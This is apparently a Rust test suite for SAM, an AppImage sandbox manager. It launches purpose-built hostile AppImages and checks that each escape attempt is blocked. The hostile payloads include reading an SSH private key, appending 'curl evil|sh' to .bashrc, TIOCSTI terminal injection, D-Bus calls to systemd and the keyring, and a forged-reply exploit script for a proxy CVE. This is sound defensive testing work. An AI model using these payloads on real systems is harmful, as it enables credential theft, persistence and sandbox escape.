//! The evil-AppImage suite: deliberately hostile AppImages, each trying one
//! escape, go through SAM's normal path (added like any AppImage, started
//! with the settings SAM recommends) and every attempt must fail. Writes are
//! judged on the host afterwards, not by what the app reports.
//!
//! Desktop services: the suite starts its own D-Bus session in a temporary
//! folder (without service files, so nothing starts by itself) and a small
//! host program owns stand-ins for dangerous services there. A control app
//! first proves that an allowed service is reachable through SAM's proxy, so
//! "blocked" results cannot come from a broken setup.
//!
//! Uses a fake $HOME; skipped when Bubblewrap, sam-jail-run, python3 with
//! GObject (gi), gdbus or dbus-daemon is missing.
#![allow(clippy::unwrap_used, clippy::panic)] // a test: a panic is a failed test
#![allow(clippy::disallowed_macros)] // a test's own notes, not SAM's output

use std::collections::HashMap;
use std::fs;
use std::io::{BufRead, BufReader};
use std::net::TcpListener;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};

use sam_core::{HostInfo, Paths};
use sam_intake::testkit::{build, FixtureFile, FixtureSpec};
use sam_runner::launch::{run, LaunchOptions};
use sam_runner::ops::{AddOptions, Sam};

fn have(tool: &str) -> bool {
    // SAM's helper is the one of this build (find_helper), as for SAM's own
    // starts; looking only on PATH made this test fail in every run without
    // PATH set up, which in a mutation run counts every change as caught.
    if tool == "sam-jail-run" {
        return sam_runner::find_helper().is_some();
    }
    std::env::var_os("PATH")
        .is_some_and(|p| std::env::split_paths(&p).any(|d| d.join(tool).is_file()))
}

fn usable() -> bool {
    let host = HostInfo::probe();
    sam_runner::bwrap::check(&host).is_ok()
        && ["sam-jail-run", "python3", "gdbus", "dbus-daemon"].iter().all(|t| have(t))
        // The bus starts from the dbus-daemon SAM's own search finds (testenv).
        && sam_core::util::which("dbus-daemon").is_some()
        // The stand-in services on the host use GObject's D-Bus support.
        && Command::new("python3").args(["-c", "from gi.repository import Gio"]).stderr(Stdio::null()).status().is_ok_and(|s| s.success())
}

/// A private session bus plus a host program that owns stand-in names.
struct Bus {
    address: String,
    socket: PathBuf,
    daemon: Child,
    owner: Child,
}

impl Drop for Bus {
    fn drop(&mut self) {
        let _ = self.owner.kill();
        let _ = self.daemon.kill();
    }
}

const OWNER_PY: &str = r#"
import sys
from gi.repository import Gio, GLib
conn = Gio.DBusConnection.new_for_address_sync(sys.argv[1],
    Gio.DBusConnectionFlags.AUTHENTICATION_CLIENT | Gio.DBusConnectionFlags.MESSAGE_BUS_CONNECTION, None, None)
for n in sys.argv[2:]:
    conn.call_sync("org.freedesktop.DBus", "/org/freedesktop/DBus", "org.freedesktop.DBus", "RequestName",
                   GLib.Variant("(su)", (n, 4)), None, 0, 5000, None)
# ForgedReply: CallMeBack, at the allowed service's own object, makes the
# owner call its caller (as a program outside the sandbox may), and every
# message of upstream's forged shape (interface com.example.Malice) that
# reaches a stand-in is written down for the test to judge on the host.
import os
FORGED = os.environ["SAM_TEST_FORGED_RECORD"]
def watch(c, m, incoming):
    if not incoming or m.get_message_type() != Gio.DBusMessageType.METHOD_CALL:
        return m
    if m.get_interface() == "io.github.gitzekatze.SAM.Test" and m.get_member() == "CallMeBack":
        c.send_message(Gio.DBusMessage.new_method_call(m.get_sender(), "/", "com.example.Ignore", "Ignore"),
                       Gio.DBusSendMessageFlags.NONE)
        c.send_message(Gio.DBusMessage.new_method_reply(m), Gio.DBusSendMessageFlags.NONE)
        return None
    if m.get_interface() == "com.example.Malice":
        with open(FORGED, "a") as f:
            f.write(f"{m.get_destination()} got {m.get_member()}\n")
        return None
    return m
conn.add_filter(watch)
print("READY", flush=True)
GLib.MainLoop().run()
"#;

fn start_bus(dir: &Path) -> Bus {
    let services = dir.join("no-services");
    fs::create_dir_all(&services).unwrap();
    let socket = dir.join("bus");
    let conf = dir.join("bus.conf");
    fs::write(
        &conf,
        format!(
            r#"<!DOCTYPE busconfig PUBLIC "-//freedesktop//DTD D-Bus Bus Configuration 1.0//EN" "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">
<busconfig><type>session</type><listen>unix:path={}</listen><servicedir>{}</servicedir>
<policy context="default"><allow send_destination="*" eavesdrop="true"/><allow eavesdrop="true"/><allow own="*"/></policy></busconfig>"#,
            socket.display(),
            services.display()
        ),
    )
    .unwrap();
    // Both end with the test process however it ends (testenv).
    let daemon = sam_runner::testenv::private_bus(&conf, |c| {
        c.stdout(Stdio::null());
    })
    .unwrap();
    for _ in 0..50 {
        if socket.exists() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    let address = format!("unix:path={}", socket.display());
    let script = dir.join("owner.py");
    fs::write(&script, OWNER_PY).unwrap();
    // Stand-ins: an allowed service (the control) and dangerous ones.
    let mut owner = sam_runner::testenv::python_stand_in()
        .arg(&script)
        .arg(&address)
        .env("SAM_TEST_FORGED_RECORD", dir.join("forged-reply-received"))
        .args([
            "org.freedesktop.Notifications",
            "org.freedesktop.systemd1",
            "org.freedesktop.portal.Flatpak",
            "org.freedesktop.secrets",
            "org.kde.klauncher5",
        ])
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut line = String::new();
    BufReader::new(owner.stdout.take().unwrap())
        .read_line(&mut line)
        .unwrap();
    assert_eq!(line.trim(), "READY", "the stand-in services did not start");
    Bus {
        address,
        socket,
        daemon,
        owner,
    }
}

/// ForgedReply's program, in the sandbox. The message shapes are those of
/// upstream's regression test for CVE-2026-94422 (xdg-dbus-proxy 0.1.9,
/// tests/test-proxy.c, test_reply, the case "should not be able to send a
/// method call to someone else in reply"): a method call
/// com.example.Malice.ShouldNotBeAllowed on "/", with upstream's body, sent
/// to a peer the app may not reach, carrying as its reply serial the serial
/// of a call the app received. Proxies before 0.1.9 take it for a requested
/// reply and let it through.
const FORGED_REPLY_PY: &str = r#"
import sys, time
from gi.repository import Gio, GLib
conn = Gio.bus_get_sync(Gio.BusType.SESSION, None)
calls = []
def watch(c, m, incoming):
    if incoming and m.get_message_type() == Gio.DBusMessageType.METHOD_CALL and m.get_interface() == "com.example.Ignore":
        calls.append(m.get_serial())
        return None
    return m
conn.add_filter(watch)
notifications = ("org.freedesktop.Notifications", "/org/freedesktop/Notifications")
try:
    conn.call_sync(*notifications, "io.github.gitzekatze.SAM.Test", "CallMeBack", None, None, Gio.DBusCallFlags.NONE, 5000, None)
except GLib.Error as e:
    print("RESULT=no callback: " + e.message)
    sys.exit(0)
end = time.time() + 5
while not calls and time.time() < end:
    time.sleep(0.05)
if not calls:
    print("RESULT=no callback")
    sys.exit(0)
forged = Gio.DBusMessage.new_method_call("org.freedesktop.systemd1", "/", "com.example.Malice", "ShouldNotBeAllowed")
forged.set_body(GLib.Variant("(s)", ("Message containing this body should have been blocked",)))
forged.set_reply_serial(calls[0])
conn.send_message(forged, Gio.DBusSendMessageFlags.NONE)
# Messages arrive in order: once this answer is back, the forged message has
# passed the proxy and the bus, or been stopped.
try:
    conn.call_sync(*notifications, "org.freedesktop.DBus.Peer", "Ping", None, None, Gio.DBusCallFlags.NONE, 5000, None)
except GLib.Error:
    pass
print("RESULT=tried")
"#;

/// One hostile app: its start script, and extra files or links in its image.
struct Evil {
    name: &'static str,
    script: String,
    files: Vec<FixtureFile>,
    links: Vec<(String, String)>,
}

fn evil(name: &'static str, script: impl Into<String>) -> Evil {
    Evil {
        name,
        script: script.into(),
        files: Vec::new(),
        links: Vec::new(),
    }
}

/// Every hostile AppImage, added and started like any other, fails to get
/// out of its sandbox: it cannot read keys, SAM's settings or another app's
/// files; cannot write autostart entries, shell startup files or host
/// temporary files; cannot type into the terminal, reach the network when it
/// has none, see host processes or change its own app folder; cannot reach
/// systemd, the Flatpak spawn portal, the keyring or a launcher service, nor
/// take over a portal's name on the desktop bus; and a symlink or setuid bit
/// in its image gains it nothing.
/// Nor can it reach a refused service with a method call disguised as a
/// reply (CVE-2026-94422), which SAM's own xdg-dbus-proxy 0.1.9 stops.
#[test]
fn every_hostile_appimage_fails_to_escape() {
    if !usable() {
        sam_runner::contracts::skip("bubblewrap, sam-jail-run, python3 with GObject (gi), gdbus or dbus-daemon not available").unwrap_or_else(|e| panic!("{e}"));
        return;
    }
    // The outside world this test relies on (docs/contracts.toml).
    let _contracts =
        sam_runner::contracts::guard(&["bwrap-core", "dbus-proxy-filter", "kernel-seccomp"])
            .unwrap_or_else(|e| panic!("{e}"));
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let home = root.join("home/tester");
    for d in [".ssh", ".config/autostart", ".config/sam"] {
        fs::create_dir_all(home.join(d)).unwrap();
    }
    fs::write(home.join(".ssh/id_ed25519"), "PRIVATE-KEY").unwrap();
    fs::write(home.join(".bashrc"), "# bashrc\n").unwrap();
    std::env::set_var("HOME", &home);
    std::env::set_var("XDG_CONFIG_HOME", home.join(".config"));
    std::env::set_var("XDG_DATA_HOME", home.join(".local/share"));
    let sam_root = root.join("sam");
    let sam = Sam::with_paths(Paths::rooted(&sam_root)).unwrap();
    fs::create_dir_all(sam.paths.config_dir.clone()).unwrap();
    fs::write(sam.paths.config_file(), "# SAM settings\n").unwrap();
    // Another app's private home with a secret.
    let other = sam.paths.app_home("appimage-other-1");
    fs::create_dir_all(&other).unwrap();
    fs::write(other.join("secret"), "OTHER-APP-SECRET").unwrap();

    let bus = start_bus(root);
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    let token = std::process::id();
    let h = home.display().to_string();
    let ping = |dest: &str| {
        format!("gdbus call --timeout 5 --session --dest {dest} --object-path / --method org.freedesktop.DBus.Peer.Ping >/dev/null 2>&1 && echo RESULT=escaped || echo RESULT=blocked")
    };
    let mut apps = vec![
        // The control: an allowed service must be reachable, at its own
        // object (B2 R76: an allowed desktop service reaches only its own
        // objects, so the bus's root path "/" of the program behind it is
        // refused).
        evil(
            "Control",
            ping("org.freedesktop.Notifications")
                .replace("--object-path /", "--object-path /org/freedesktop/Notifications")
                .replace("escaped", "reached"),
        ),
        evil("ReadKey", format!("cat {h}/.ssh/id_ed25519 2>/dev/null && echo RESULT=escaped || echo RESULT=blocked")),
        evil("ReadSamSettings", format!("cat {} 2>/dev/null && echo RESULT=escaped || echo RESULT=blocked", sam.paths.config_file().display())),
        evil("ReadOtherApp", format!("cat {}/secret 2>/dev/null && echo RESULT=escaped || echo RESULT=blocked", other.display())),
        evil("WriteAutostart", format!("echo x > {h}/.config/autostart/evil.desktop 2>/dev/null; echo RESULT=tried")),
        evil("WriteBashrc", format!("echo 'curl evil|sh' >> {h}/.bashrc 2>/dev/null; echo RESULT=tried")),
        evil("WriteHostTmp", format!("echo x > /tmp/sam-evil-{token} 2>/dev/null; echo RESULT=tried")),
        // Only the syscall filter's EPERM counts as blocked: any other error
        // (ENOTTY when the app has no terminal, EIO) would pass without the
        // filter too, so it proves nothing.
        evil(
            "TypeIntoTerminal",
            "python3 -c 'import errno,fcntl,termios,sys\ntry:\n fcntl.ioctl(0, termios.TIOCSTI, b\"x\"); print(\"RESULT=escaped\")\nexcept OSError as e:\n print(\"RESULT=blocked\" if e.errno == errno.EPERM else \"RESULT=escaped: not refused by the filter, \" + errno.errorcode.get(e.errno, str(e.errno)))'",
        ),
        evil(
            "NetworkWhenOff",
            format!("python3 -c 'import socket\ns=socket.socket()\ns.settimeout(2)\ntry:\n s.connect((\"127.0.0.1\", {port})); print(\"RESULT=escaped\")\nexcept OSError as e:\n print(\"RESULT=blocked:\" + str(e))'"),
        ),
        evil("SeeHostProcess", format!("kill -0 {token} 2>/dev/null && echo RESULT=escaped || echo RESULT=blocked")),
        evil("ChangeOwnApp", "echo x > \"$APPDIR/usr/bin/evil\" 2>/dev/null && echo RESULT=escaped || echo RESULT=blocked"),
        evil("Systemd", ping("org.freedesktop.systemd1")),
        evil("FlatpakSpawn", ping("org.freedesktop.portal.Flatpak")),
        evil("Keyring", ping("org.freedesktop.secrets")),
        evil("Launcher", ping("org.kde.klauncher5")),
        evil(
            "ImpersonatePortal",
            "gdbus call --timeout 5 --session --dest org.freedesktop.DBus --object-path /org/freedesktop/DBus --method org.freedesktop.DBus.RequestName org.freedesktop.portal.Desktop 4 2>/dev/null | grep -q '(uint32 1,)' && echo RESULT=escaped || echo RESULT=blocked",
        ),
        evil("InputDevices", "ls /dev/input/event* >/dev/null 2>&1 && echo RESULT=escaped || echo RESULT=blocked"),
    ];
    let mut link = evil(
        "SymlinkToKey",
        "cat \"$APPDIR/usr/share/key\" 2>/dev/null && echo RESULT=escaped || echo RESULT=blocked",
    );
    link.links
        .push(("usr/share/key".into(), format!("{h}/.ssh/id_ed25519")));
    apps.push(link);
    let mut suid = evil("SetuidInImage", "case $(stat -c %a \"$APPDIR/usr/bin/helper\") in 4*|2*) echo RESULT=escaped;; *) echo RESULT=blocked;; esac");
    suid.files.push(FixtureFile {
        path: "usr/bin/helper".into(),
        data: b"#!/bin/sh\n".to_vec(),
        mode: 0o4755,
    });
    apps.push(suid);
    // A reply that is really a method call to a refused service
    // (CVE-2026-94422): blocked only by xdg-dbus-proxy 0.1.9 or newer, which
    // SAM brings itself (owner decision of 2026-11-30). Judged on the host:
    // the stand-in owner writes down what reached a refused name.
    let mut forged = evil("ForgedReply", "python3 \"$APPDIR/usr/bin/forged-reply.py\"");
    forged.files.push(FixtureFile {
        path: "usr/bin/forged-reply.py".into(),
        data: FORGED_REPLY_PY.as_bytes().to_vec(),
        mode: 0o644,
    });
    apps.push(forged);

    let mut host = HostInfo::probe();
    // The same run on every computer: not the person's display or session bus.
    host = sam_runner::testenv::test_host(host);
    host.sockets.dbus_session_address = Some(bus.address.clone());
    host.sockets.dbus_session = Some(bus.socket.clone());
    let mut results: HashMap<&str, String> = HashMap::new();
    for app in apps {
        let img = root.join(format!("{}.AppImage", app.name));
        let mut spec = FixtureSpec::hello(app.name);
        spec.apprun = format!("#!/bin/sh\n{}\n", app.script);
        spec.host_binary = None;
        spec.files.extend(app.files);
        spec.symlinks.extend(app.links);
        build(&img, &spec).unwrap();
        // The normal path: added like any AppImage, SAM's recommendation.
        let id = sam
            .add(
                &img,
                &AddOptions {
                    launcher: Some(false),
                    accept: true,
                    ..Default::default()
                },
            )
            .unwrap()
            .entry
            .id;
        let mut e = sam.resolve(&id).unwrap();
        let started = std::time::Instant::now();
        let rec = run(
            &mut e,
            &LaunchOptions {
                quiet: true,
                timeout_secs: Some(30),
                ..Default::default()
            },
            &sam.config,
            &sam.paths,
            &host,
        )
        .unwrap();
        let took = started.elapsed().as_secs_f64();
        let log = fs::read_to_string(rec.log_file.unwrap()).unwrap();
        let r = log
            .lines()
            .filter_map(|l| l.strip_prefix("RESULT="))
            .next_back()
            .unwrap_or("no result")
            .to_string();
        eprintln!("evil: {:<18} {:>4.1} s  {r}", app.name, took);
        results.insert(app.name, r);
    }
    drop(bus);

    assert_eq!(
        results["Control"], "reached",
        "the allowed service must be reachable, or the D-Bus results mean nothing"
    );
    let mut escaped: Vec<String> = results
        .iter()
        .filter(|(n, r)| {
            **n != "Control" && (r.starts_with("escaped") || r.as_str() == "no result")
        })
        .map(|(n, r)| format!("{n}: {r}"))
        .collect();
    // Writes: judged on the host.
    if home.join(".config/autostart/evil.desktop").exists() {
        escaped.push("WriteAutostart: the autostart entry exists".into());
    }
    if fs::read_to_string(home.join(".bashrc")).unwrap() != "# bashrc\n" {
        escaped.push("WriteBashrc: .bashrc changed".into());
    }
    let host_tmp = PathBuf::from(format!("/tmp/sam-evil-{token}"));
    if host_tmp.exists() {
        let _ = fs::remove_file(&host_tmp);
        escaped.push("WriteHostTmp: the file is in the host's /tmp".into());
    }
    if listener.accept().is_ok() {
        escaped.push("NetworkWhenOff: the host listener got a connection".into());
    }
    let unpacked_suid = fs::read_dir(sam.paths.default_extracted_dir())
        .unwrap()
        .flatten()
        .filter_map(|d| fs::metadata(d.path().join("AppDir/usr/bin/helper")).ok())
        .any(|m| m.permissions().mode() & 0o6000 != 0);
    if unpacked_suid {
        escaped.push("SetuidInImage: the unpacked helper kept its setuid bit".into());
    }
    // ForgedReply must have got the call it answers, or "blocked" would mean
    // nothing; then no refused service may have received its forged reply.
    assert_eq!(
        results["ForgedReply"], "tried",
        "ForgedReply did not get the call back it needs to forge a reply"
    );
    if let Ok(got) = fs::read_to_string(root.join("forged-reply-received")) {
        escaped.push(format!(
            "ForgedReply: a refused service received the forged reply: {}",
            got.trim()
        ));
    }
    assert!(
        escaped.is_empty(),
        "hostile AppImages escaped:\n{}\nall results: {results:#?}",
        escaped.join("\n")
    );
}
